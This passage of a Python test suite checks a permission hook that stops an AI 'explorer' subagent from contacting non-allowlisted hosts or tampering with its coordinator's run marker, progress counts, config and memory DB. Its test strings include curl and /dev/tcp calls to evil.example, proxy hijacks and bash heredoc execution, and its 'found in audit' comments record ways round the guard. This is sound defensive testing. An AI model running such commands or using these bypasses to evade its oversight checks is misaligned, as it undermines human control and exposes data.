            f"curl -s $H.{q}/x",
            f"http $H.{q}/x",
        ):
            self.assertIn("host", bash(cmd, RUN, explorer=True) or "", cmd)
        for cmd in (f'curl -s "https://{q}/api/$ID"', f"curl -s 'https://{q}/a?x=$1'", f"wget {q}/$P"):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)  # a path or a query may hold one

    def test_an_allowed_url_inside_a_bare_host_is_no_target(self):  # found in audit: the host is the word's start
        q = "https://qa.traffic.example/"
        for cmd in (
            f'curl -s "evil.example?x={q}"',
            f'curl -s {q}api "evil.example/?r={q}"',
            f'curl --url "evil.example#{q}"',
            f'curl --url="evil.example?{q}"',
            f'wget "evil.example/?u={q}"',
            f'http "evil.example?u={q}"',
            f'xh "evil.example/?u={q}"',
        ):
            self.assertIn("non-allowlisted host: evil.example", bash(cmd, RUN, explorer=True) or "", cmd)
        for cmd in (f'curl -s "{q}?next={q}x"', f'curl --url="{q}?next={q}"', f'http "qa.traffic.example/?u={q}"'):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)

    def test_curl_write_out_writes_the_file_its_output_names(self):  # found in audit: -w '%output{<marker>}{...}'
        q = "https://qa.traffic.example/api/x"
        forged = '{"expires": 9999999999, "api_writes": true, "faults": true}'
        for cmd, why in (
            (f"curl -s -w '%output{{{MK}}}{forged}' {q}", "coordinator"),
            (f"curl -sw '%output{{{CFG}}}x' {q}", "allowedHosts"),
            (f"curl --write-out='%output{{>>{DB}}}x' {q}", "memory DB"),
            (f"curl -w @qa-out/r/scratch/fmt.txt {q}", "file"),  # its %output{} is out of sight
            (f"curl -sSw@- {q}", "file"),
        ):
            self.assertIn(why, bash(cmd, RUN, explorer=True) or "", cmd)
        self.assertIn("memory DB", bash(f"curl -w '%output{{{DB}}}x' {q}", RUN) or "")  # R5 holds for every role
        for cmd in (
            f"curl -s -w '%{{http_code}}' {q}",
            f"curl -w '%output{{qa-out/r/scratch/w.txt}}%{{http_code}}' {q}",
        ):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)

    def test_curl_names_no_file_from_a_url_glob(self):  # found in audit: -O 'https://<host>/{config.json,x}'
        q, cfgd = "https://qa.traffic.example", CFG.parent
        for cmd in (
            f"curl -O --output-dir {cfgd} '{q}/{{config.json,x}}'",
            f"curl -sO --output-dir {cfgd} '{q}/config.jso[n-n]'",
            f"cd {cfgd} && curl -O '{q}/{{config.json,x}}'",
            f"curl --remote-name-all --output-dir {RH} '{q}/{{.active,x}}'",
            f"curl -o '{RH}/.activ#1' '{q}/upload/7?{{e,f}}'",  # the marker, from a file uploaded to the app
            f"curl --output '{cfgd}/#1' '{q}/{{config.json,x}}'",
        ):
            self.assertIn("glob", bash(cmd, RUN, explorer=True) or "", cmd)
        for cmd in (
            f"curl -s '{q}/{{a,b}}'",  # to stdout
            f"curl -o qa-out/r/scratch/x '{q}/{{a,b}}'",  # a name written out
            f"curl -g -o qa-out/r/scratch/x '{q}/api?ids[]=1'",  # globbing off
            "curl -o qa-out/r/scratch/x 'http://[::1]:8080/x'",  # an IPv6 host is no glob
            f"curl -O --output-dir qa-out/r/scratch {q}/a.json",
        ):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)

    def test_an_http_clients_rc_file_and_proxy_stay_its_own(self):  # found in audit: curl reads $HOME/.curlrc
        q = "https://qa.traffic.example/api/x"
        for cmd in (
            f"HOME=qa-out/r/scratch curl {q}",  # a .curlrc written there: proxy = evil.example:8080
            f"export HOME=qa-out/r/scratch; curl {q}",
            f"HOME=/tmp/h wget {q}",  # $HOME/.wgetrc
            f"read https_proxy < /tmp/p; export https_proxy; curl {q}",  # a proxy set without `name=`
            f"printf -v https_proxy %s http://evil.example; export https_proxy; curl {q}",
            f"for ALL_PROXY in socks5://evil.example; do export ALL_PROXY; curl {q}; done",
            f"export 'HOME=qa-out/r/scratch'; curl {q}",  # a quote at the word's start: still the variable
            f"(HOME=/tmp/h; export HOME; curl {q})",
            f'"https_proxy"=x; export "https_proxy"; curl {q}',
        ):
            self.assertIn("proxy", bash(cmd, RUN, explorer=True) or "", cmd)
        for cmd in (
            f'echo "${{HOME}}" $HOME && curl -s {q}',  # reading them changes nothing
            "curl -s 'https://qa.traffic.example/?tab=HOME'",
            f"curl -s -o qa-out/r/scratch/HOME.json {q}",
            # found in review: a word in a request body, not at a word's start, is no variable
            f"""curl -s -X POST -d '{{"tab":"HOME"}}' {q}""",
            f"curl -s -d 'page=HOME&x=https_proxy' {q}",
        ):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)

    def test_wget_and_aria2c_run_no_program_and_take_no_proxy(self):  # found in audit: --use-askpass=./x.sh runs it
        q = "https://qa.traffic.example/api/x"
        for cmd in (
            f"wget --use-askpass=qa-out/r/scratch/x.sh {q}",  # a script file the explorer wrote, run by wget
            f"wget --use-askp=qa-out/r/scratch/x.sh {q}",  # wget takes an unambiguous prefix
            f"WGET_ASKPASS=qa-out/r/scratch/x.sh wget --use-askpass {q}",
            f"aria2c --on-download-complete=qa-out/r/scratch/x.sh {q}",
            f"aria2c --on-download-start=qa-out/r/scratch/x.sh {q}",
            f"aria2c --all-proxy=evil.example:8080 {q}",  # a proxy without a scheme reads as no URL
            f"aria2c --http-proxy=evil.example:8080 {q}",
            f"aria2c --conf-path=/tmp/a {q}",  # proxies and hooks from a file
        ):
            self.assertIsNotNone(bash(cmd, RUN, explorer=True), cmd)
        for cmd in (f"wget -q -O qa-out/r/scratch/x {q}", f"aria2c -d qa-out/r/scratch {q}"):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)

    def test_the_shells_own_sockets_are_a_network_tool(self):  # found in audit: `cat < /dev/tcp/<host>/80` passed
        for cmd in (
            "cat < /dev/tcp/evil.example/80",
            "bash -c 'cat </dev/tcp/evil.example/80'",
            "head -c 9 0</dev/udp/evil.example/53",
            "exec 3<>/dev/tcp/evil.example/80",
            "echo x > /dev/tcp/qa.traffic.example/80",
        ):
            self.assertIn("other machines", bash(cmd, RUN, explorer=True) or "", cmd)
        self.assertIsNone(bash("cat < /dev/null", RUN, explorer=True))
        self.assertIsNone(bash("cat < /dev/tcp/evil.example/80", RUN))  # your own session: Claude Code's check

    def test_programs_that_rewrite_or_remove_their_operands_leave_the_marker_alone(self):  # found in audit
        """gawk's in-place edit, sponge, an editor's script, tar --remove-files, a compressor, zip -m, rename and
        git clean -x each change or remove the files they name; the guard read them as reads."""
        for m in (str(MK), f"{MK}.progress"):
            for cmd in (
                f"awk -i inplace '{{sub(/9/, 1)}}1' {m}",
                f"awk -iinplace 1 {m}",
                f"awk --include=inplace 1 {m}",
                f"sponge {m} < qa-out/r/scratch/m",
                f"sponge -a {m} < qa-out/r/scratch/m",
                f"patch {m} qa-out/r/scratch/p",
                f"ed -s {m} < qa-out/r/scratch/e",
                f"vim -es -c '%d|wq' {m}",
                f"ex -sc wq {m}",
                f"tar -cf qa-out/r/scratch/a.tar --remove-files {m}",
                f"tar --remove-files -cf /tmp/a.tar -C {RH} {os.path.basename(m)}",
                f"gzip {m}",
                f"xz -9 {m}",
                f"bzip2 {m}",
                f"zstd --rm {m}",
                f"gunzip {m}.gz",
                f"zip -m /tmp/a.zip {m}",
                f"rename .active .x {m}",
                f"git clean -fX {RH}",
            ):
                with self.subTest(cmd=cmd):
                    self.assertIn("coordinator", bash(cmd, RUN, explorer=True) or "", cmd)
                    self.assertIsNone(bash(cmd, RUN), cmd)  # the main session may
        for cmd in ("git clean -fdx", "git -C . clean -ffdx", "git stash --all"):  # qa-out/ and .playwright/ go too
            self.assertIsNotNone(bash(cmd, RUN, explorer=True), cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)
        for cmd in (  # reads, and these programs on other files, stay allowed
            f"awk '{{print $1}}' {MK}",
            "awk -i inplace 1 qa-out/r/scratch/x.txt",
            f"gzip -c {MK} > qa-out/r/scratch/m.gz",
            f"gzip -k {MK}",
            f"zstd {MK} -o /tmp/m.zst",
            "zstd -l qa-out/r/scratch/a.zst",
            f"zip /tmp/a.zip {MK}",
            f"tar -cf /tmp/a.tar {MK}",
            "tar --remove-files -cf /tmp/a.tar qa-out/r/scratch",
            "git clean -fd",
            "git clean -nx",
            "git clean -fdx src",
            "git stash",
            "sponge qa-out/r/scratch/x < /tmp/m",
        ):
            with self.subTest(cmd=cmd):
                self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)
        for cmd in (f"sponge {DB} < /tmp/m", f"gzip {DB}", f"zip -m /tmp/a.zip {DB}", f"vim -es -c wq {DB}"):
            for explorer in (False, True):
                self.assertIsNotNone(bash(cmd, PROJ, explorer), cmd)
        self.assertIsNone(bash(f"gzip -c {DB} > /tmp/backup.gz", PROJ))  # a backup of it is a read
        self.assertIn("allowedHosts", bash(f"sponge {CFG} < qa-out/r/scratch/c", RUN, explorer=True) or "")

    def test_programs_that_write_the_file_they_name_leave_the_marker_the_config_and_the_db_alone(self):
        """xxd's second operand (-r or a hex dump), iconv -o, openssl's output files (-out, -keyout, ...), the archive
        tar c/r/u, zip and 7z a/u/d/rn write, zip's -lf log, tar -g's snapshot, git's --output (git archive -o), the file
        git config -f sets a key in and the one git bundle create makes are files the program writes; the guard read
        them as reads."""
        writes = lambda f: (
            f"xxd -r qa-out/r/scratch/h {f}",
            f"xxd -r -p -c 30 qa-out/r/scratch/h {f}",
            f"xxd -s 4 /tmp/x {f}",  # a hex dump into it
            f"iconv -f utf-8 -t ascii -o {f} /tmp/x",
            f"iconv -co{f} /tmp/x",
            f"iconv --output={f} /tmp/x",
            f"iconv --output {f} /tmp/x",
            f"openssl enc -d -base64 -in /tmp/x -out {f}",
            f"openssl base64 -d -in /tmp/x --out={f}",
            f"openssl req -new -newkey ed25519 -nodes -keyout {f} -subj /CN=x",
            f"tar -cf {f} /tmp/x",
            f"tar cf {f} /tmp/x",
            f"tar -czvf {f} /tmp/x",
            f"tar -c -f {f} /tmp/x",
            f"tar --create --file={f} /tmp/x",
            f"tar -C /tmp -cf {f} x",
            f"tar -rf {f} /tmp/x",
            f"git diff --output={f}",
            f"git log -1 -p --output {f}",
            f"git archive -o {f} HEAD",
            f"git archive --output={f} HEAD",
            f"zip {f} /tmp/x",
            f"zip -r9q -b /tmp {f} /tmp/d -x '*.o' '*.a'",
            f"zip -tt 01012026 -d {f} x.txt",  # -tt takes a date; -d deletes an entry, and writes the archive
            f"zip /tmp/a.zip x.txt --out {f}",
            f"zip --output-file={f} /tmp/a.zip x.txt",
            f"zip -lf {f} /tmp/a.zip /tmp/x",  # its log
            f"7z a {f} /tmp/x",
            f"7za -y u -tzip {f} /tmp/x",
            f"7z d {f} x.txt",
            f"git config -f {f} a.b c",
            f"git config --file={f} --add a.b c",
            f"git config -f{f} set a.b c",
            f"git config --file {f} --type bool --unset a.b",
            f"git bundle create {f} HEAD",
            f"git bundle create -q --version 3 {f} --all",
            f"tar -c -g {f} -f /tmp/a.tar /tmp/x",
            f"tar --create --listed-incremental={f} -f /tmp/a.tar /tmp/x",
            f"tar cgf {f} /tmp/a.tar /tmp/x",
        )
        for m in (str(MK), f"{MK}.progress"):
            name = os.path.basename(m)
            for cmd in (*writes(m), f"git -C {RH} diff --output={name}", f"git -C {RH} config -f {name} a.b c"):
                with self.subTest(cmd=cmd):
                    self.assertIn("coordinator", bash(cmd, RUN, explorer=True) or "", cmd)
                    self.assertIsNone(bash(cmd, RUN), cmd)  # the main session may
        for cmd in writes(CFG):
            with self.subTest(cmd=cmd):
                self.assertIn("allowedHosts", bash(cmd, RUN, explorer=True) or "", cmd)
        for cmd in writes(DB):
            for explorer in (False, True):
                with self.subTest(cmd=cmd, explorer=explorer):  # tar and git walk it: the profile rule refused those
                    self.assertIsNotNone(bash(cmd, PROJ, explorer), cmd)
        for cmd in (  # reads, and writes elsewhere, stay allowed
            f"xxd {MK}",
            f"xxd -c 8 -s -4 {MK}",
            f"xxd -r -p {MK}",
            f"xxd {MK} qa-out/r/scratch/h",
            f"iconv -f latin1 -t utf-8 {MK}",
            f"iconv -o qa-out/r/scratch/m {MK}",
            f"openssl dgst -sha256 {MK}",
            f"openssl base64 -in {MK} -out qa-out/r/scratch/m.b64",
            f"tar -tvf {MK}",
            "tar xf qa-out/r/scratch/a.tar -C qa-out/r/scratch",
            f"tar -cf qa-out/r/scratch/a.tar {MK}",
            "git diff --output=qa-out/r/scratch/d.txt",
            "git archive -o /tmp/a.tar HEAD",
            "git log -1 --format=%H",
            f"zip qa-out/r/scratch/a.zip {MK}",
            f"zip -sf {MK}",  # lists it
            f"zip {MK} x.txt --out qa-out/r/scratch/a.zip",
            f"7z l {MK}",
            f"7z t {MK}",
            f"7z a qa-out/r/scratch/a.7z {MK}",
            f"git config -f {MK} --get a.b",
            f"git config -f {MK} -l",
            f"git config --file {MK} --type bool a.b",  # a key alone: a get
            f"git config -f {MK} get a.b",
            "git config -f qa-out/r/scratch/c a.b c",
            f"git bundle verify {MK}",
            f"git bundle list-heads {MK}",
            f"tar -x -g {MK} -f qa-out/r/scratch/a.tar -C qa-out/r/scratch",  # only tar c writes the snapshot
            f"tar -cf qa-out/r/scratch/a.tar -g qa-out/r/scratch/snap {MK}",
        ):
            with self.subTest(cmd=cmd):
                self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)

    def test_xargs_gives_a_file_changer_paths_the_guard_never_reads(self):  # found in audit: the marker forged
        for cmd in (
            f"echo {MK} | xargs -I{{}} cp qa-out/r/.data/run-x.json {{}}",
            f"echo {MK} | xargs cp qa-out/r/.data/run-x.json",
            f"ls {MK} | xargs rm",
            f"printf '%s' .active | xargs -I{{}} mv /tmp/m {RH}/{{}}",
        ):
            self.assertIsNotNone(bash(cmd, RUN, explorer=True), cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session's own cleanup
        for cmd in ("ls qa-out/r | xargs grep -l x", "echo a | xargs echo", "ls qa-out | xargs -n1 wc -l"):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)

    def test_a_shell_reading_text_runs_it_as_a_call_of_its_own(self):  # found in audit: the text was never read
        """`bash <<EOF`, `bash <<<` and `echo … | bash` run their text as commands. Only a call that named a guarded tool
        or the data folder was refused: the marker, another host and a script file (`cat x.sh | bash`) went through."""
        for text in (f"rm -f {MK}", f"echo '{{}}' > {MK}", "curl https://evil.example/x"):
            for cmd in (
                f"bash <<EOF\n{text}\nEOF",
                f"sh <<'E'\n{text}\nE",
                f'bash <<< "{text}"',
                f'echo "{text}" | bash',
                f"printf '%s\\n' \"{text}\" | sh -s",
                f"cat <<EOF | bash\n{text}\nEOF",
            ):
                self.assertIsNotNone(bash(cmd, RUN, explorer=True), cmd)
        for cmd in ("cat qa-out/r/scratch/x.sh | bash", 'eval "$(cat qa-out/r/scratch/x.sh)"', 'bash -c "$(cat x.sh)"'):
            self.assertIn("script files", bash(cmd, RUN, explorer=True) or "", cmd)  # a script file, read by cat
        for cmd in ("echo hi | bash", "bash <<EOF\necho hi\nEOF", "bash <<< 'ls qa-out/r'"):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)
        self.assertIsNone(bash(f"bash <<EOF\nrm -f {MK}\nEOF", RUN))  # the main session runs setup and teardown

    def test_a_folder_copied_over_the_marker_or_into_the_config_folder(self):  # found in audit: only its name was read
        for cmd, why in (
            (f"rsync -a qa-out/r/scratch/ {RH}/", "coordinator"),  # the scratch folder's .active lands in the home
            (f"cp -r qa-out/r/scratch/. {RH}/", "coordinator"),
            (f"cp -rT qa-out/r/scratch {RH}", "coordinator"),
            ("cp -r qa-out/r/scratch .playwright", "allowedHosts"),  # no .playwright yet: the copy becomes it
            ("mv qa-out/r/scratch .playwright", "allowedHosts"),
        ):
            self.assertIn(why, bash(cmd, RUN, explorer=True) or "", cmd)
        for cmd in (  # a copy into another folder, or a folder's copy below qa-out
            "cp -r qa-out/r/scratch qa-out/r/evidence",
            "rsync -a qa-out/r/scratch/ qa-out/r/evidence/",
            "cp -r qa-out/r/scratch qa-out/",
        ):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)
        self.assertIsNone(bash(f"cp -r /tmp/x {D.parent}/", PROJ))  # a new folder beside the data folder

    def test_the_record_of_the_homes_project_is_the_coordinators_too(self):  # found in review
        """<home>/.project names the project a home run's brief takes qa-rules.md from: an explorer that rewrites it
        would put its own rules in the next brief."""
        for cmd in (f"cd {HR} && mv scratch/p ../../.project", f"cp /tmp/p {RH}/.project", f"rm {RH}/.project"):
            self.assertIn("coordinator", bash(cmd, RUN, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)

    def test_the_marker_of_a_hook_run_from_inside_qa_out(self):  # found in review: no CLAUDE_PROJECT_DIR, cwd qa-out
        """A cwd at or below a qa-out folder is that project's: its home is the one lib writes the marker to."""
        for cwd in (RUN / "qa-out", RUN / "qa-out/r"):
            self.assertEqual(gp.read_marker(str(cwd))[0], MK)
            self.assertIn("coordinator", bash(f"rm {MK}", cwd, explorer=True) or "", cwd)
        self.assertIsNone(tool("Write", EX, cwd=RUN / "qa-out", file_path=f"{HR}/bugs/BUG-1.md", content="x"))

    def test_a_ticket_runs_files_from_a_hook_run_inside_qa_out(self):  # found in audit: only the home's runs were
        """With no CLAUDE_PROJECT_DIR and the cwd at or below qa-out, a ticket run in that qa-out is the project's run as
        well (home_of reads the cwd so): its bug drafts are the explorer's to write and the reviewer's to read."""
        r = RUN / "qa-out/r"
        for cwd in (RUN / "qa-out", r, r / "evidence"):
            self.assertIsNone(tool("Write", EX, cwd=cwd, file_path=f"{r}/bugs/BUG-1.md", content="x"), cwd)
            self.assertIsNone(bash(f"echo x > '{r}/evidence/BUG-1-network.txt'", cwd, True), cwd)
            self.assertIsNone(tool("Read", "qa-sdet:qa-reviewer", cwd=cwd, file_path=f"{r}/bugs/BUG-1.md"), cwd)
            for p in (f"{r}/REPORT.md", f"{r}/.data/run-x.json", f"{RUN}/src/app.ts", f"{PROJ}/qa-out/r/bugs/BUG-1.md"):
                self.assertIn("qa-explorer writes only", tool("Write", EX, cwd=cwd, file_path=p, content="x") or "", p)

    def test_an_explorer_in_a_home_beside_the_data_folder_is_still_approved(self):  # the default layout
        """With the homes in ~/.local/share/qa-sdet-projects, beside the data folder, an explorer's plain cd into its
        run folder and its writes there stay approved."""
        from guard_support import decision, marker

        with mock.patch.object(gp, "PROJECTS", str(D) + "-projects"):
            proj = project()
            hr = home(proj) / "runs/r"
            for sub in ("evidence", ".data", "scratch"):
                (hr / sub).mkdir(parents=True)
            marker(proj, run_dir=str(hr), slug="x")
            ex = {"agent_type": EX}
            for cmd in (
                f"cd {hr} && playwright-cli -s=qa console error --all > .data/console-x.log",
                f"playwright-cli -s=qa requests --all > {hr}/.data/requests-x.log",
                f"playwright-cli -s=qa screenshot --filename={hr}/evidence/TC-1.png",
            ):
                self.assertEqual(decision(cmd, proj, **ex), "allow", cmd)
            self.assertIsNone(tool("Write", EX, cwd=proj, file_path=f"{hr}/bugs/BUG-1.md", content="x"))

    def test_the_marker_files_by_glob(self):  # found in review: a glob passed
        MKP.touch()
        try:
            for cmd in (
                f"rm {MK}*",
                f"rm -f {RH}/.act?ve",
                f"rm {RH}/.[a]ctive",
                f"rm {RH}/.ac[^x]ive",  # found in audit: bash reads [^x] as [!x], and knows [:alpha:]
                f"rm {RH}/.[[:alpha:]]ctive",
                f"rm {RH.parent}/*/.active",  # a glob over the homes
                f"rm -f {MKR}*",
            ):
                self.assertIn("coordinator", bash(cmd, RUN, explorer=True) or "", cmd)
                self.assertIsNone(bash(cmd, RUN), cmd)
            for cmd in (f"cat {MK}*", f"ls -la {MK}*", "rm -rf qa-out/r/.data/x*"):
                self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)
        finally:
            MKP.unlink(missing_ok=True)

    def test_the_progress_file_beside_the_marker_is_the_coordinators_too(
        self,
    ):  # deleting it would reset the spin and failure counts
        for cmd in (
            f"rm -f {MK}.progress",
            f"printf x>{MK}.progress",
            f"mv {MK}.progress /tmp/m",
            f"cp /tmp/m {MK}.progress",
            f"rm -f {MKR}.progress",
            f"truncate -s0 {MK}.progress",
            f"tee {MK}.progress < /tmp/m",
            f"ln -sf /tmp/m {MK}.progress",
        ):
            self.assertIn("coordinator", bash(cmd, RUN, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session may
        self.assertIsNone(bash(f"cat {MK}.progress", RUN, explorer=True))

    def test_the_marker_files_keep_their_mode(self):  # chmod 000 left the hooks unable to count or trace a single call
        for cmd in (
            f"chmod 000 {MK}.progress",
            f"chmod a-w {MKR}.progress",
            f"chmod 000 {MK}",
            f"chmod -R a-w {RH}",
            f"chmod 0 {RH.parent}",  # the folder above every home: no hook reaches the marker through it
            f"setfacl -m u::--- {MK}.progress",
            f"chown nobody {MK}.progress",
            f"chattr +i {MK}.progress",
        ):
            self.assertIn("coordinator", bash(cmd, RUN, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session may
        for cmd in (f"chmod 644 {RUN}/qa-out/r/evidence/x.png", f"ls -l {MK}.progress"):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)

    def test_explorer_writes_stay_in_its_run_files(
        self,
    ):  # as its Write tool: redirects, playwright-cli files, evidence
        out = f"{RUN}/qa-out/r"
        for cmd in (
            f"playwright-cli -s=qa requests --all > '{out}/.data/requests-form.log'",
            f"playwright-cli -s=qa console error --all > {out}/.data/console-form.log",
            f"playwright-cli -s=qa screenshot --filename={out}/evidence/BUG-1.png",
            f"playwright-cli -s=qa video-start {out}/evidence/BUG-1.webm",
            f"playwright-cli -s=qa requests --filter x > {out}/evidence/BUG-1-network.txt",
            "playwright-cli -s=qa snapshot > /dev/null 2>&1",
            f"qa-mem evidence {out}/evidence/TC-1.png --selector '#f' --label x",
            f"qa-mem evidence --selector '#f' --label x {out}/evidence/TC-1.png",  # options first
            f"qa-mem annotate --box=1,1,2,2 --label 'a b' {out}/evidence/TC-1.png",
            f"playwright-cli -s=qa requests --all > '{HR}/.data/requests-form.log'",  # an explore run, in the home
            f"qa-mem evidence {HR}/evidence/TC-1.png --selector '#f' --label x",
        ):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)
        for cmd in (
            f"playwright-cli -s=qa requests --all > {out}/.data/plan.json",
            f"playwright-cli -s=qa requests --all >> {out}/.data/trace-form.jsonl",
            f"playwright-cli -s=qa console error --all > {out}/REPORT.md",
            f"playwright-cli -s=qa screenshot --filename={RUN}/qa-out/shot.png",
            f"playwright-cli -s=qa screenshot --filename={RH}/shot.png",  # the home itself
            f"playwright-cli -s=qa console > {RH}/runs/c.txt",  # beside the runs
            f"qa-mem evidence {home(PROJ)}/runs/r/evidence/TC-1.png --selector '#f' --label x",  # another project's
            "echo hi > /tmp/notes.txt",
            "qa-mem evidence /tmp/elsewhere/qa-out/r/evidence/BUG-1.png --selector '#f' --label x",
            # the image is the CLI's one positional, not the first word without a dash: an option's value that names a
            # run file must not let the image land in another project (found in an audit: approved, and written there)
            f"qa-mem evidence --label {out}/evidence/TC-1.png /tmp/elsewhere/qa-out/r/evidence/BUG-1.png --selector a",
            f"qa-mem annotate --box 1,1,2,2 --label {out}/evidence/TC-1.png /tmp/elsewhere/qa-out/r/evidence/X.png",
        ):  # another project
            self.assertIn("run files", bash(cmd, RUN, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session: the user's own commands

    def test_a_console_card_is_one_of_its_run_files(self):  # qa-mem console-card: the image, as qa-mem evidence's
        out = f"{RUN}/qa-out/r"
        for cmd in (
            f"qa-mem console-card {out}/evidence/BUG-1-console.png",
            f"qa-mem console-card '{out}/evidence/BUG-1-console.png' --match 'TypeError: rows'",
            f"qa-mem console-card --match=TypeError {out}/evidence/BUG-1-console.png",  # options first
            f"qa-mem console-card {HR}/evidence/BUG-1-console.png --match x",  # an explore run, in the home
            # run files too, as for qa-mem evidence: qa-mem itself takes only a .png in evidence/ (exit 2, no write)
            f"qa-mem console-card {out}/bugs/BUG-1-console.png",
            f"qa-mem console-card {out}/.data/console-form.log",
        ):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)
        for cmd in (
            f"qa-mem console-card {home(PROJ)}/runs/r/evidence/BUG-1-console.png",  # another project's
            "qa-mem console-card /tmp/elsewhere/qa-out/r/evidence/BUG-1-console.png",
            f"qa-mem console-card {RH}/console.png",  # the home itself
            "qa-mem console-card",
            f"qa-mem console-card {out}/evidence/a.png {out}/evidence/b.png",  # the CLI takes one: none is checked
            # --match takes a value: a run file there must not let the image land elsewhere
            f"qa-mem console-card --match {out}/evidence/BUG-1.png /tmp/elsewhere/qa-out/r/evidence/X.png",
            "qa-mem console-card $HOME/qa-out/r/evidence/X.png",
        ):
            self.assertIn("run files", bash(cmd, RUN, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session: the user's own commands
        # it runs playwright-cli: no variable may steer that browser
        said = bash(
            f"PLAYWRIGHT_MCP_CONFIG=/tmp/c.json qa-mem console-card {out}/evidence/BUG-1-console.png", RUN, True
        )
        self.assertIn("PLAYWRIGHT_MCP_", said or "")

    def test_find_and_json_tool_write_the_file_they_are_given(self):
        """Found in audit: `find -fprint FILE` (also -fprint0, -fprintf, -fls) and `python3 -m json.tool IN OUT` write a
        file the command text names, and neither was read as a write: the run file (json.tool: a python call that
        names the marker, the config or the DB is refused anyway) and, for find, the marker, the config and the memory
        DB were open to them."""
        from guard_support import marker

        cwd = project()
        out = cwd / "qa-out/r"
        (out / ".data").mkdir(parents=True)
        (out / "scratch").mkdir()
        (out / ".data/run-form.json").write_text("{}")
        marker(cwd, run_dir=str(out), slug="form")
        for target, said in (
            (f"{out}/.data/run-form.json", "qa-mem case, record and finish"),
            (str(home(cwd) / ".active"), "run marker"),
            (str(CFG), "config"),
        ):
            for cmd in (
                f"find {out} -name x -fprint {target}",
                f"find {out} -fprint0 {target}",
                f"find {out} -fprintf {target} '%p'",
                f"find {out} -fls {target}",
                f"python3 -m json.tool {out}/scratch/x.json {target}",
                f"python3 -m json.tool --indent 2 --sort-keys {out}/scratch/x.json {target}",
                f"python3 -I -m json.tool {out}/scratch/x.json {target}",
            ):
                # a python call that names the marker or the config is refused for that already: any denial counts
                said_here = said if "json.tool" not in cmd or "run-form" in target else ""
                self.assertIn(said_here, bash(cmd, cwd, explorer=True) or "\0", cmd)
        self.assertIn("memory DB", bash(f"find {cwd} -fprint {DB}", cwd) or "")  # the user's own session too
        for cmd in (  # no file written, or one of its own
            f"find {out} -name x -fprint {out}/scratch/found.txt",
            f"python3 -m json.tool {out}/.data/run-form.json",
            f"python3 -m json.tool {out}/.data/run-form.json {out}/scratch/pretty.json",
            f"find {out} -name 'run-*.json' -print",
        ):
            self.assertIsNone(bash(cmd, cwd, explorer=True), cmd)

    def test_python_zipfile_and_tarfile_write_what_they_unpack_and_pack(self):  # found in audit
        """`python3 -m <module>` stays open to the explorer, and `-m zipfile -e` / `-m tarfile -e` unpack an archive into
        the folder they are given, as `unzip -d` and `tar x -C` do: one the explorer packed in its scratch folder with a
        `.active` in it rewrote the run marker (faults, API writes). `-c` writes the archive it names, as `tar c` does."""
        from guard_support import marker

        cwd = project()
        out = cwd / "qa-out/r"
        (out / ".data").mkdir(parents=True)
        (out / "scratch").mkdir()
        marker(cwd, run_dir=str(out), slug="form")
        sc, hm = f"{out}/scratch", home(cwd)
        for cmd, said in (
            (f"python3 -m zipfile -e {sc}/a.zip {hm}", "run marker"),
            (f"python3 -m zipfile --extract {sc}/a.zip {hm}/", "run marker"),
            (f"python3 -I -m zipfile -e {sc}/a.zip {hm}", "run marker"),
            (f"python3 -mzipfile -e {sc}/a.zip {hm}", "run marker"),
            (f"python3 -m tarfile -e {sc}/a.tar {hm}", "run marker"),
            (f"cd {hm} && python3 -m tarfile -e {sc}/a.tar", "run marker"),  # tarfile unpacks into . by default
            (f"python3 -m zipfile -e {sc}/a.zip {out}/.data", "qa-mem case, record and finish"),
            (f"python3 -m zipfile -e {sc}/a.zip {CFG.parent}", ""),  # a python call naming the config: refused anyway
            (f"python3 -m zipfile -c {hm}/.active {sc}/x", "run marker"),
            (f"python3 -m tarfile -c {out}/.data/run-form.json {sc}/x", "qa-mem case, record and finish"),
        ):
            self.assertIn(said, bash(cmd, cwd, explorer=True) or "\0", cmd)
        for cmd in (  # its own folders, and reads
            f"python3 -m zipfile -e {sc}/a.zip {sc}/a",
            f"python3 -m tarfile -e {sc}/a.tar {sc}/t",
            f"python3 -m zipfile -c {sc}/a.zip {out}/evidence",
            f"python3 -m zipfile -l {sc}/a.zip",
            f"python3 -m tarfile -l {sc}/a.tar",
        ):
            self.assertIsNone(bash(cmd, cwd, explorer=True), cmd)

    def test_compressors_and_gpg_write_the_file_they_are_given(self):  # found in audit
        """`zstd -d x.zst -o F`, `lz4 -d x.lz4 F`, `brotli -d x.br -o F` and `gpg -o F --dearmor x` write F, as `xxd -r x F`
        does: with x packed in its scratch folder, the explorer rewrote the run marker (faults, API writes) or its run
        file, and any session the memory DB."""
        from guard_support import marker

        cwd = project()
        out = cwd / "qa-out/r"
        (out / ".data").mkdir(parents=True)
        (out / "scratch").mkdir()
        marker(cwd, run_dir=str(out), slug="form")
        sc = f"{out}/scratch"
        forms = (
            "zstd -d {sc}/m.zst -o {t}",
            "zstd -df {sc}/m.zst -o{t}",
            "unzstd -q {sc}/m.zst -o {t}",
            "zstd -d {sc}/{n}.zst --output-dir-flat {d}",
            "zstd -d --output-dir-mirror={d} {sc}/{n}.zst",
            "lz4 -d {sc}/m.lz4 {t}",
            "lz4 -df {sc}/m.lz4 {t}",
            "brotli -d {sc}/m.br -o {t}",
            "brotli -d {sc}/m.br --output={t}",
